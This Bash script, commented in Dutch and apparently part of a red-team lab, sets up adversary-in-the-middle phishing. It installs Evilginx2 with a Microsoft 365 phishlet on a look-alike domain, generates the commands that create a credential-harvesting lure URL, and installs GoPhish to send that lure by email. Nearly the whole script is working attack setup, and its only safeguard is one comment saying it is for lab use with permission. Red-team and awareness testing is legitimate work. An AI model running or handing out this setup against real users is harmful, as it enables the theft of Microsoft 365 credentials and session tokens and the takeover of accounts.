#!/usr/bin/env bash
# ============================================================
# Fase 1 — AiTM Phishing Setup met Evilginx2
# MITRE: T1566.002 (Spearphishing Link) + T1557 (AiTM)
# TACTIC: Initial Access
# ============================================================
# Wat dit script doet:
#   1. Evilginx2 downloaden en installeren (Linux/Ubuntu)
#   2. Phishlet en lure configureren
#   3. GoPhish installeren voor e-mailcampagne
#
# Vereisten:
#   - Ubuntu 22.04 VM (buiten Azure, bv. DigitalOcean/lokaal)
#   - Domeinnaam geconfigureerd: A-record → server-IP
#   - Poorten 443, 80, 53 open in firewall
#
# GEBRUIK: Enkel in labomgeving met toestemming

set -euo pipefail

DOMAIN="${1:-healthbridge-verify.be}"
SERVER_IP="${2:-$(curl -s ifconfig.me)}"
PHISHLET_DIR="/root/.evilginx/phishlets"

echo "==> Domein:    $DOMAIN"
echo "==> Server-IP: $SERVER_IP"
echo ""

# --- 1. Evilginx2 installeren ---
echo "==> Evilginx2 installeren..."
if ! command -v evilginx &>/dev/null; then
    apt-get update -qq
    apt-get install -y git golang-go

    git clone https://github.com/kgretzky/evilginx2.git /opt/evilginx2
    cd /opt/evilginx2
    make
    cp build/evilginx /usr/local/bin/evilginx
fi
echo "    OK"

# --- 2. Phishlet plaatsen ---
echo "==> Phishlet kopiëren..."
mkdir -p "$PHISHLET_DIR"
cp "$(dirname "$0")/../configs/microsoft365.yaml" "$PHISHLET_DIR/microsoft365.yaml"
echo "    OK"

# --- 3. Evilginx2 configuratiescript genereren ---
echo "==> Configuratiescript genereren..."
cat > /tmp/evilginx_setup.txt << EOF
config domain $DOMAIN
config ip $SERVER_IP
config redirect_url https://www.office.com
phishlets hostname microsoft365 $DOMAIN
phishlets enable microsoft365
lures create microsoft365
lures get-url 0
EOF

echo ""
echo "==> Evilginx2 handmatig starten:"
echo "    evilginx -p $PHISHLET_DIR -developer"
echo ""
echo "==> Voer in de Evilginx2-shell de volgende commando's in:"
cat /tmp/evilginx_setup.txt
echo ""

# --- 4. GoPhish installeren ---
echo "==> GoPhish installeren..."
if ! command -v gophish &>/dev/null; then
    GOPHISH_VERSION="0.12.1"
    wget -q "https://github.com/gophish/gophish/releases/download/v${GOPHISH_VERSION}/gophish-v${GOPHISH_VERSION}-linux-64bit.zip" \
        -O /tmp/gophish.zip
    unzip -q /tmp/gophish.zip -d /opt/gophish
    chmod +x /opt/gophish/gophish
fi

echo ""
echo "==> GoPhish starten:"
echo "    /opt/gophish/gophish"
echo "    Admin panel: https://localhost:3333 (standaard wachtwoord: gophish)"
echo ""
echo "==> Campagne-instelling:"
echo "    - Phishing URL in template: gebruik de Evilginx2 lure-URL van stap 3"
echo "    - E-mailtemplate: red-team/configs/gophish_template.html"
echo "    - Doelwit: test-mailbox in Entra ID labomgeving"
